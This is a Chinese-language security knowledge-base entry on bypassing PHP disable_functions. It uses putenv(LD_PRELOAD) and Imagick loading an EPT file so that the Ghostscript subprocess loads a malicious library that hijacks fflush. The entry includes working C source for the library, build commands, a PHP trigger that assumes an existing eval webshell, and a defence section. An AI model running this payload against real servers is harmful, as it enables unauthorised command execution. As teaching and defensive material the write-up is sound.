---
id: web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush
title: PHP disable_functions 绕过：Imagick 处理 EPT 触发 Ghostscript 子进程，putenv(LD_PRELOAD) 劫持 gs 的 fflush（policy.xml 禁 PS/PDF/EPI/XPS 时 EPT 仍可用）
type: scenario
domain: web
path: web/php/rce
technique: imagick-ept-ghostscript-delegate-ldpreload-fflush-hijack
tags:
- php
- rce
- disable-functions
- ld-preload
- putenv
- imagick
- imagemagick
- ghostscript
- ept
- policy-xml
- fflush
- bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1341
  verified_at: '2026-12-17T01:46:56+08:00'
  notes: 已对照原文全文与六张图片核对：disable_functions 列表、imagick 3.4.3RC2/ImageMagick 6.9.7-4、policy.xml 禁 PS/EPI/PDF/XPS 而 EPT 可用、strace execve 调 gs、readelf 符号 fflush、LD_PRELOAD 劫持 .so 源码（补全原文缺的分号引号）均一致
url: /docs/web/php/rce/web-php-rce-disable-functions-imagick-ept-ghostscript-ldpreload-fflush/
draft: false
kb_aliases:
- Imagick EPT LD_PRELOAD
- Ghostscript 劫持 fflush
- ImageMagick 调 gs 绕过 disable_functions
- putenv LD_PRELOAD Imagick
- EPT 绕过 policy.xml
- disable_functions Imagick
- gs fflush hook
---

## 一句话结论

当 `disable_functions` 禁掉命令执行函数与 `mail()` 但未禁 `putenv()`、且装有 php-imagick 时，可用 `putenv('LD_PRELOAD=<hack.so>')` 配合 `new Imagick('1.ept')`：ImageMagick 处理需要 Ghostscript 的 EPT 格式时会 exec `gs`，`gs` 子进程继承 `LD_PRELOAD` 并加载恶意 .so，劫持 `fflush` 等 libc 函数执行任意命令；ImageMagick 新版 `policy.xml` 禁用了 PS/EPI/PDF/XPS 四个 coder，而 EPT 不在禁用列表里，成为可用的 Ghostscript 入口。

## 原理

- `disable_functions` 只约束 PHP 函数；`putenv` 未被禁用时可以设置环境变量。`LD_PRELOAD` 只对新启动的进程生效（glibc 动态链接器加载），所以需要一个 exec 触发点。
- `mail()` 被禁后，用 php-imagick 制造子进程：ImageMagick 支持 200+ 格式，其中依赖 Ghostscript 的有 `EPI EPS EPS2 EPS3 EPSF EPSI EPT PDF PS PS2 PS3`。
- 新版 ImageMagick 在 `/etc/ImageMagick-6/policy.xml` 中默认禁用了 Ghostscript 相关 coder：`PS`、`EPI`、`PDF`、`XPS` 均为 `rights="none"`（`Imagick('1.pdf')` 直接报 `not authorized`）；上面列表里只剩 `EPT` 可用。
- 用 `convert 1.png ept:1.ept` 生成 EPT 文件后 `new Imagick('1.ept')` 不再报错，`strace -f php index.php 2>&1 | grep -C2 execve` 可见 execve 依次尝试 `/usr/lib/jvm/java-8-openjdk-amd64/bin/gs`、`/usr/local/sbin/gs`、`/usr/local/bin/gs` 等路径的 `gs`（最终命中系统 Ghostscript）。
- `readelf -Ws /usr/bin/gs` 查看其动态符号（如 `fflush@GLIBC_2.2.5`、`fwrite@GLIBC_2.2.5`），选一个会被调用的 libc 函数覆盖同名符号：恶意 .so 中的 `fflush()` 先 `unsetenv("LD_PRELOAD")`（避免递归），再 `system(getenv("CMD"))`。
- 由于执行 `system()` 的是 `gs` 子进程而非 PHP，`system()` 是 libc 调用，不受 `disable_functions` 约束；执行身份为 Web 用户。
- 原文备注：ImageMagick 会调用的外部程序不止 Ghostscript，其他 delegate 也可作为 exec 触发点。

## 触发条件

- 已有 PHP 代码执行（如 `eval($_POST['backdoor'])`），`disable_functions` 禁用 `system/exec/shell_exec/popen/proc_open/passthru/symlink/link/syslog/imap_open/ld/mail` 等但未禁 `putenv`。
- 安装了 php-imagick（原文 imagick 3.4.3RC2 / ImageMagick 6.9.7-4 Q16 x86_64）。
- `open_basedir` 允许的目录可写（能落地 .so 与 EPT 文件）；可执行 `convert` 或已有可用的 EPT 样本。
- `policy.xml` 允许 EPT coder；目标为 glibc Linux，架构与编译的 .so 一致。

## 利用步骤

1. 看 `phpinfo()`/`disable_functions` 与 Imagick 版本（模块 3.4.3RC2、ImageMagick 6.9.7-4 Q16、支持格式列表）。
2. 用 `convert 1.png ept:1.ept` 生成 EPT 文件（PDF 等会因 policy.xml 报 `not authorized`）。
3. `strace -f php index.php 2>&1 | grep -C2 execve` 确认 Imagick 读 EPT 时 exec 了 `gs`。
4. `readelf -Ws /usr/bin/gs` 选择劫持函数（原文选 `fflush`），编译恶意 .so。
5. 通过后门写入 .so 与 1.ept，执行 `putenv('LD_PRELOAD=.../hack.so'); putenv('CMD=/readflag > .../flag.txt'); $img = new Imagick('.../1.ept');`，再读 flag.txt。

## PoC

恶意 .so（原文示例，补全了原文缺失的分号与引号）：

```c
#include <stdlib.h>
#include <string.h>
void payload() {
    const char* cmd = getenv("CMD");
    system(cmd);
}
int fflush() {
    if (getenv("LD_PRELOAD") == NULL) { return 0; }
    unsetenv("LD_PRELOAD");
    payload();
}
```

```bash
gcc -shared -fPIC -o hack.so hack.c
convert 1.png ept:1.ept
```

```php
putenv('LD_PRELOAD=/tmp/<dir>/hack.so');
putenv('CMD=/readflag > /tmp/<dir>/flag.txt');
$img = new Imagick('/tmp/<dir>/1.ept');
echo file_get_contents('/tmp/<dir>/flag.txt');
```

原文未在本库环境复跑。

## 变体与关联

- 同一触发点的其他 putenv 用法：[[web-php-rce-disable-functions-imagick-ept-putenv-path-gs-hijack]]（覆盖 PATH 让 gs 指向恶意程序）、[[web-php-rce-disable-functions-imagick-magick-configure-path-delegates-rce]]（MAGICK_CONFIGURE_PATH 自定义 delegates.xml）。
- 同一 LD_PRELOAD 思路的其他触发点：[[web-php-rce-disable-functions-ld-preload]]（mail/sendmail）、[[web-php-rce-disable-functions-errorlog-sh-shared-lib-constructor]]（error_log → /bin/sh）、[[web-php-rce-imagick-wmv-ffmpeg-delegate-ldpreload]]（Imagick wmv→ffmpeg delegate）。
- 其它 ImageMagick 命令执行：[[web-php-rce-imagemagick-cve-2016-3714-mvg-command-injection]]（ImageTragick MVG）。
- 边界：`putenv` 被禁、policy.xml 把 EPT 也禁掉（或全面禁 Ghostscript）、目标 musl/Alpine、架构/glibc 不匹配时失效。

## 检测与防御

- 禁用 `putenv` 及各类环境变量改写入口；精简 disable_functions 时把 `putenv`、`error_log`、`mb_send_mail` 一并考虑。
- ImageMagick `policy.xml` 把 Ghostscript 相关 coder（含 EPT）全部设为 `rights="none"`，或用 `policy domain="delegate"` 限制 delegate；不需要图像处理则移除 imagick 扩展。
- 检测：请求后进程环境出现 `LD_PRELOAD`；`gs` 子进程由 php-fpm 拉起且加载了 /tmp 下 .so（`/proc/<pid>/maps`）；Web 目录/tmp 出现 ELF 共享库与 .ept 文件；/tmp 出现命令输出文件。
